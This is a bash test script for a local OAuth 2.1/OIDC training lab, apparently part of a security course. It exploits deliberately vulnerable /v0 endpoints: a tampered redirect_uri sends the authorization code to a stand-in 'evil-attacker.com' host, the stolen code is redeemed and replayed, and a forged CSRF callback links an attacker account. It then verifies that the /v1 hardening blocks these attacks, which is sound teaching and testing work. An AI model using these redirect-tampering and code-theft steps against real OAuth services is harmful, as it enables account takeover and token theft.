#!/usr/bin/env bash
set -e

DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
PORT=8635
BASE="http://127.0.0.1:${PORT}"
FAILURES=0
COOKIE_JAR=/tmp/oauth-range-cookies.txt

TAMPERED_URI="https://app.meridian.bank.evil-attacker.com/oauth/callback"
REGISTERED_URI="https://app.meridian.bank/oauth/callback"
CLIENT_ID="meridian-mobile-app"
# RFC 7636 Appendix B PKCE test vector.
VERIFIER="dBjftJeZ4CVP-mB92K27uhbUJU1p1r_wW1gFWFOEjXk"
CHALLENGE="E9Melhoa2OwvFrEMTJguCHaoeK1t8URWbuGJSstw-cM"

echo "════════════════════════════════════════════════════════════════"
echo " Chapter 35 OAuth 2.1 & OIDC: Automated Exploit PoC"
echo "════════════════════════════════════════════════════════════════"

# Build and start server in background if not already running
if ! curl -s "${BASE}/labs" >/dev/null 2>&1; then
    echo "Starting local range on ${BASE}..."
    (cd "${DIR}" && go run ./cmd/range > /tmp/oauth-range.log 2>&1 &)
    RANGE_PID=$!
    trap "kill -9 ${RANGE_PID} 2>/dev/null || true" EXIT
    for i in {1..30}; do
        if curl -s "${BASE}/labs" >/dev/null 2>&1; then break; fi
        sleep 0.2
    done
fi

curl -s -X POST "${BASE}/reset" >/dev/null

echo ""
echo "=== 1. Exploiting Redirect URI Tampering on /v0/authorize (real 302) ==="
echo "Submitting tampered redirect_uri: ${TAMPERED_URI} ..."
AUTH0="${BASE}/v0/authorize?client_id=${CLIENT_ID}&response_type=code&redirect_uri=${TAMPERED_URI}&state=test_state_123"

AUTH0_HEADERS=$(curl -s -D - -o /dev/null "${AUTH0}")
LOC0=$(printf '%s' "${AUTH0_HEADERS}" | grep -i '^location:' | tr -d '\r' | sed 's/^[Ll]ocation:[[:space:]]*//')
echo "Redirect Location: ${LOC0}"

if printf '%s' "${LOC0}" | grep -q "app.meridian.bank.evil-attacker.com" && printf '%s' "${LOC0}" | grep -q "code="; then
    echo ">> Confirmed: the real 302 shipped the authorization code to the attacker host."
else
    echo "Error: v0 authorize did not redirect the code to the attacker host (Location: ${LOC0})"
    FAILURES=$((FAILURES+1))
fi

CODE0=$(printf '%s' "${LOC0}" | sed -n 's/.*[?&]code=\([^&]*\).*/\1/p')
if [ -z "${CODE0}" ]; then
    echo "Error: could not extract the exfiltrated authorization code"
    FAILURES=$((FAILURES+1))
fi

DIAG0=$(curl -s "${AUTH0}&format=json")
FLAG1=$(printf '%s' "${DIAG0}" | grep -o 'FLAG{[^"]*}' | head -n 1 || true)
if [ -n "${FLAG1}" ]; then
    echo ">> Exploit successful! Captured Redirect Flag: ${FLAG1}"
    VERIFY1=$(curl -s -G "${BASE}/verify" --data-urlencode "lab=redirect" --data-urlencode "flag=${FLAG1}")
    echo ">> Verification Result: ${VERIFY1}"
    if ! printf '%s' "${VERIFY1}" | grep -q '"solved":true'; then
        echo "Error: redirect flag verification failed"
        FAILURES=$((FAILURES+1))
    fi
else
    echo "Error: no redirect-tampering flag from diagnostics: ${DIAG0}"
    FAILURES=$((FAILURES+1))
fi

echo "Redeeming the stolen code at /v0/token (no PKCE verifier needed)..."
TOK0=$(curl -s -X POST "${BASE}/v0/token" \
    -d grant_type=authorization_code -d client_id="${CLIENT_ID}" \
    --data-urlencode "code=${CODE0}" --data-urlencode "redirect_uri=${TAMPERED_URI}")
if printf '%s' "${TOK0}" | grep -q '"access_token"' && printf '%s' "${TOK0}" | grep -q '"user":"alice@meridian.bank"'; then
    echo ">> Confirmed: victim tokens issued to the attacker's code redemption."
else
    echo "Error: stolen code redemption failed: ${TOK0}"
    FAILURES=$((FAILURES+1))
fi

echo "Redeeming the SAME code again (v0 never enforces single-use)..."
TOK0B=$(curl -s -X POST "${BASE}/v0/token" \
    -d grant_type=authorization_code -d client_id="${CLIENT_ID}" \
    --data-urlencode "code=${CODE0}" --data-urlencode "redirect_uri=${TAMPERED_URI}")
if printf '%s' "${TOK0B}" | grep -q '"code_reused":true'; then
    echo ">> Confirmed: code reuse succeeded and was merely reported, never blocked."
else
    echo "Error: expected reuse to succeed in v0: ${TOK0B}"
    FAILURES=$((FAILURES+1))
fi

echo ""
echo "=== 2. Testing Exact-Match + PKCE Hardening on /v1/authorize ==="
V1_TAMPERED_STATUS=$(curl -s -o /dev/null -w "%{http_code}" \
    "${BASE}/v1/authorize?client_id=${CLIENT_ID}&response_type=code&redirect_uri=${TAMPERED_URI}")
echo "HTTP status for tampered URI: ${V1_TAMPERED_STATUS} (expected 400)"
if [ "${V1_TAMPERED_STATUS}" -ne 400 ]; then
    echo "Error: v1 accepted the tampered redirect"
    FAILURES=$((FAILURES+1))
fi

V1_NOPKCE_STATUS=$(curl -s -o /dev/null -w "%{http_code}" \
    "${BASE}/v1/authorize?client_id=${CLIENT_ID}&response_type=code&redirect_uri=${REGISTERED_URI}")
echo "HTTP status for exact URI without PKCE: ${V1_NOPKCE_STATUS} (expected 400, OAuth 2.1 requires PKCE)"
if [ "${V1_NOPKCE_STATUS}" -ne 400 ]; then
    echo "Error: v1 accepted an authorize request without PKCE"
    FAILURES=$((FAILURES+1))
fi

rm -f "${COOKIE_JAR}"
AUTH1="${BASE}/v1/authorize?client_id=${CLIENT_ID}&response_type=code&redirect_uri=${REGISTERED_URI}&code_challenge=${CHALLENGE}&code_challenge_method=S256"
AUTH1_HEADERS=$(curl -s -D - -o /dev/null -c "${COOKIE_JAR}" "${AUTH1}")
LOC1=$(printf '%s' "${AUTH1_HEADERS}" | grep -i '^location:' | tr -d '\r' | sed 's/^[Ll]ocation:[[:space:]]*//')
SETCOOKIE1=$(printf '%s' "${AUTH1_HEADERS}" | grep -i '^set-cookie:' | head -n 1 | tr -d '\r' || true)
echo "Redirect Location: ${LOC1}"
echo "Set-Cookie: ${SETCOOKIE1}"
CODE1=$(printf '%s' "${LOC1}" | sed -n 's/.*[?&]code=\([^&]*\).*/\1/p')
STATE1=$(printf '%s' "${LOC1}" | sed -n 's/.*[?&]state=\([^&]*\).*/\1/p')

if [ -n "${CODE1}" ] && [ -n "${STATE1}" ] && printf '%s' "${SETCOOKIE1}" | grep -qi 'oauth_state='; then
    echo ">> Confirmed: real 302 with code + server-generated state and the HttpOnly oauth_state cookie."
else
    echo "Error: expected a 302 with code, state, and the oauth_state cookie"
    FAILURES=$((FAILURES+1))
fi

echo "Exchanging the code with a WRONG verifier (must fail)..."
WRONG_VERIFIER_RES=$(curl -s -X POST "${BASE}/v1/token" \
    -d grant_type=authorization_code -d client_id="${CLIENT_ID}" \
    --data-urlencode "code=${CODE1}" --data-urlencode "redirect_uri=${REGISTERED_URI}" \
    -d code_verifier=wrong_verifier_value)
if printf '%s' "${WRONG_VERIFIER_RES}" | grep -q 'invalid_grant'; then
    echo ">> Confirmed: PKCE mismatch rejected: ${WRONG_VERIFIER_RES}"
else
    echo "Error: wrong verifier was not rejected: ${WRONG_VERIFIER_RES}"
    FAILURES=$((FAILURES+1))
fi

echo "Exchanging the code with the correct RFC 7636 verifier..."
TOK1=$(curl -s -X POST "${BASE}/v1/token" \
    -d grant_type=authorization_code -d client_id="${CLIENT_ID}" \
    --data-urlencode "code=${CODE1}" --data-urlencode "redirect_uri=${REGISTERED_URI}" \
    --data-urlencode "code_verifier=${VERIFIER}")
ACCESS1=$(printf '%s' "${TOK1}" | sed -n 's/.*"access_token":"\([^"]*\)".*/\1/p')
REFRESH1=$(printf '%s' "${TOK1}" | sed -n 's/.*"refresh_token":"\([^"]*\)".*/\1/p')
if [ -n "${ACCESS1}" ] && [ -n "${REFRESH1}" ] && printf '%s' "${TOK1}" | grep -q '"pkce_enforced":true'; then
    echo ">> Confirmed: PKCE S256 exchange succeeded with access + refresh tokens."
else
    echo "Error: correct PKCE exchange failed: ${TOK1}"
    FAILURES=$((FAILURES+1))
fi

echo "Replaying the spent code (must fail and revoke the family)..."
REPLAY_RES=$(curl -s -X POST "${BASE}/v1/token" \
    -d grant_type=authorization_code -d client_id="${CLIENT_ID}" \
    --data-urlencode "code=${CODE1}" --data-urlencode "redirect_uri=${REGISTERED_URI}" \
    --data-urlencode "code_verifier=${VERIFIER}")
if printf '%s' "${REPLAY_RES}" | grep -q 'reuse detected'; then
    echo ">> Confirmed: code replay rejected with reuse detection."
else
    echo "Error: code replay was not rejected: ${REPLAY_RES}"
    FAILURES=$((FAILURES+1))
fi

echo "Confirming the family's refresh token died with the revocation..."
DEAD_REFRESH_RES=$(curl -s -X POST "${BASE}/v1/token" \
    -d grant_type=refresh_token -d client_id="${CLIENT_ID}" \
    --data-urlencode "refresh_token=${REFRESH1}")
if printf '%s' "${DEAD_REFRESH_RES}" | grep -q 'invalid_grant'; then
    echo ">> Confirmed: refresh token from the reused-code family is revoked."
else
    echo "Error: family refresh token still works: ${DEAD_REFRESH_RES}"
    FAILURES=$((FAILURES+1))
fi

echo ""
echo "=== 3. Testing Refresh Token Rotation + Reuse Detection (fresh family) ==="
AUTH2="${BASE}/v1/authorize?client_id=${CLIENT_ID}&response_type=code&redirect_uri=${REGISTERED_URI}&code_challenge=${CHALLENGE}&code_challenge_method=S256"
LOC2=$(curl -s -D - -o /dev/null "${AUTH2}" | grep -i '^location:' | tr -d '\r' | sed 's/^[Ll]ocation:[[:space:]]*//')
CODE2=$(printf '%s' "${LOC2}" | sed -n 's/.*[?&]code=\([^&]*\).*/\1/p')
TOK2=$(curl -s -X POST "${BASE}/v1/token" \
    -d grant_type=authorization_code -d client_id="${CLIENT_ID}" \
    --data-urlencode "code=${CODE2}" --data-urlencode "redirect_uri=${REGISTERED_URI}" \
    --data-urlencode "code_verifier=${VERIFIER}")
REFRESH_A=$(printf '%s' "${TOK2}" | sed -n 's/.*"refresh_token":"\([^"]*\)".*/\1/p')

ROT=$(curl -s -X POST "${BASE}/v1/token" \
    -d grant_type=refresh_token -d client_id="${CLIENT_ID}" \
    --data-urlencode "refresh_token=${REFRESH_A}")
REFRESH_B=$(printf '%s' "${ROT}" | sed -n 's/.*"refresh_token":"\([^"]*\)".*/\1/p')
if [ -n "${REFRESH_B}" ] && [ "${REFRESH_B}" != "${REFRESH_A}" ] && printf '%s' "${ROT}" | grep -q '"refresh_rotated":true'; then
    echo ">> Confirmed: refresh rotated to a new token."
else
    echo "Error: refresh did not rotate: ${ROT}"
    FAILURES=$((FAILURES+1))
fi

ROT_REPLAY=$(curl -s -X POST "${BASE}/v1/token" \
    -d grant_type=refresh_token -d client_id="${CLIENT_ID}" \
    --data-urlencode "refresh_token=${REFRESH_A}")
if printf '%s' "${ROT_REPLAY}" | grep -q 'reuse detected'; then
    echo ">> Confirmed: refresh replay detected; family revoked."
else
    echo "Error: refresh replay was not detected: ${ROT_REPLAY}"
    FAILURES=$((FAILURES+1))
fi

ROT_B_DEAD=$(curl -s -X POST "${BASE}/v1/token" \
    -d grant_type=refresh_token -d client_id="${CLIENT_ID}" \
    --data-urlencode "refresh_token=${REFRESH_B}")
if printf '%s' "${ROT_B_DEAD}" | grep -q 'invalid_grant'; then
    echo ">> Confirmed: rotated-in refresh token revoked with the family."
else
    echo "Error: rotated-in refresh token still works: ${ROT_B_DEAD}"
    FAILURES=$((FAILURES+1))
fi

echo ""
echo "=== 4. Exploiting CSRF Account Linking on /v0/callback ==="
echo "Submitting OAuth callback with NO state parameter..."
RESP_CSRF0=$(curl -s -X POST "${BASE}/v0/callback" \
    -H "Content-Type: application/json" \
    -d '{"code":"authcode_sample_982","state":"","attacker_oauth_sub":"evil_user_99"}')
FLAG2=$(printf '%s' "${RESP_CSRF0}" | grep -o 'FLAG{[^"]*}' | head -n 1 || true)
if [ -n "${FLAG2}" ]; then
    echo ">> Exploit successful! Captured CSRF Flag: ${FLAG2}"
    VERIFY2=$(curl -s -G "${BASE}/verify" --data-urlencode "lab=csrf" --data-urlencode "flag=${FLAG2}")
    echo ">> Verification Result: ${VERIFY2}"
    if ! printf '%s' "${VERIFY2}" | grep -q '"solved":true'; then
        echo "Error: CSRF flag verification failed"
        FAILURES=$((FAILURES+1))
    fi
else
    echo "Error: no CSRF flag: ${RESP_CSRF0}"
    FAILURES=$((FAILURES+1))
fi

echo "Submitting an attacker-chosen static state (also accepted unverified)..."
RESP_CSRF0B=$(curl -s -X POST "${BASE}/v0/callback" \
    -H "Content-Type: application/json" \
    -d '{"code":"authcode_sample_982","state":"static_state_123","attacker_oauth_sub":"evil_user_99"}')
if printf '%s' "${RESP_CSRF0B}" | grep -q '"state_verified":false' && printf '%s' "${RESP_CSRF0B}" | grep -q '"linked":true'; then
    echo ">> Confirmed: unverified static state still links the attacker identity."
else
    echo "Error: static state callback did not link: ${RESP_CSRF0B}"
    FAILURES=$((FAILURES+1))
fi

echo ""
echo "=== 5. Testing State-Cookie Hardening on /v1/callback ==="
V1_CSRF_MISSING=$(curl -s -o /dev/null -w "%{http_code}" -X POST "${BASE}/v1/callback" \
    -H "Content-Type: application/json" \
    -d '{"code":"authcode_sample_982","state":""}')
echo "HTTP status for missing state: ${V1_CSRF_MISSING} (expected 403)"
if [ "${V1_CSRF_MISSING}" -ne 403 ]; then
    echo "Error: v1 accepted a callback without state"
    FAILURES=$((FAILURES+1))
fi

V1_CSRF_WRONG=$(curl -s -o /dev/null -w "%{http_code}" -X POST "${BASE}/v1/callback" \
    -H "Content-Type: application/json" \
    -d '{"code":"authcode_sample_982","state":"nonce_csrf_alice_772189"}')
echo "HTTP status for wrong state (no session cookie): ${V1_CSRF_WRONG} (expected 403)"
if [ "${V1_CSRF_WRONG}" -ne 403 ]; then
    echo "Error: v1 accepted a callback with an unverified state"
    FAILURES=$((FAILURES+1))
fi

# Fresh authorize through the cookie jar, then complete the callback with the
# matching state and a strict PKCE exchange.
rm -f "${COOKIE_JAR}"
AUTH3="${BASE}/v1/authorize?client_id=${CLIENT_ID}&response_type=code&redirect_uri=${REGISTERED_URI}&code_challenge=${CHALLENGE}&code_challenge_method=S256"
LOC3=$(curl -s -D - -o /dev/null -c "${COOKIE_JAR}" "${AUTH3}" | grep -i '^location:' | tr -d '\r' | sed 's/^[Ll]ocation:[[:space:]]*//')
CODE3=$(printf '%s' "${LOC3}" | sed -n 's/.*[?&]code=\([^&]*\).*/\1/p')
STATE3=$(printf '%s' "${LOC3}" | sed -n 's/.*[?&]state=\([^&]*\).*/\1/p')

V1_CSRF_OK=$(curl -s -X POST "${BASE}/v1/callback" \
    -H "Content-Type: application/json" -b "${COOKIE_JAR}" \
    -d "{\"code\":\"${CODE3}\",\"state\":\"${STATE3}\",\"code_verifier\":\"${VERIFIER}\",\"client_id\":\"${CLIENT_ID}\"}")
if printf '%s' "${V1_CSRF_OK}" | grep -q '"state_verified":true' && printf '%s' "${V1_CSRF_OK}" | grep -q '"access_token"'; then
    echo ">> Confirmed: matching state cookie verified and the code redeemed inside the callback."
else
    echo "Error: valid state callback failed: ${V1_CSRF_OK}"
    FAILURES=$((FAILURES+1))
fi

echo ""
if [ "${FAILURES}" -ne 0 ]; then
    echo "════════════════════════════════════════════════════════════════"
    echo " Chapter 35 checks FAILED: ${FAILURES} failure(s)."
    echo "════════════════════════════════════════════════════════════════"
    exit 1
fi

echo "════════════════════════════════════════════════════════════════"
echo " All Chapter 35 OAuth 2.1 & OIDC checks passed."
echo "════════════════════════════════════════════════════════════════"
exit 0
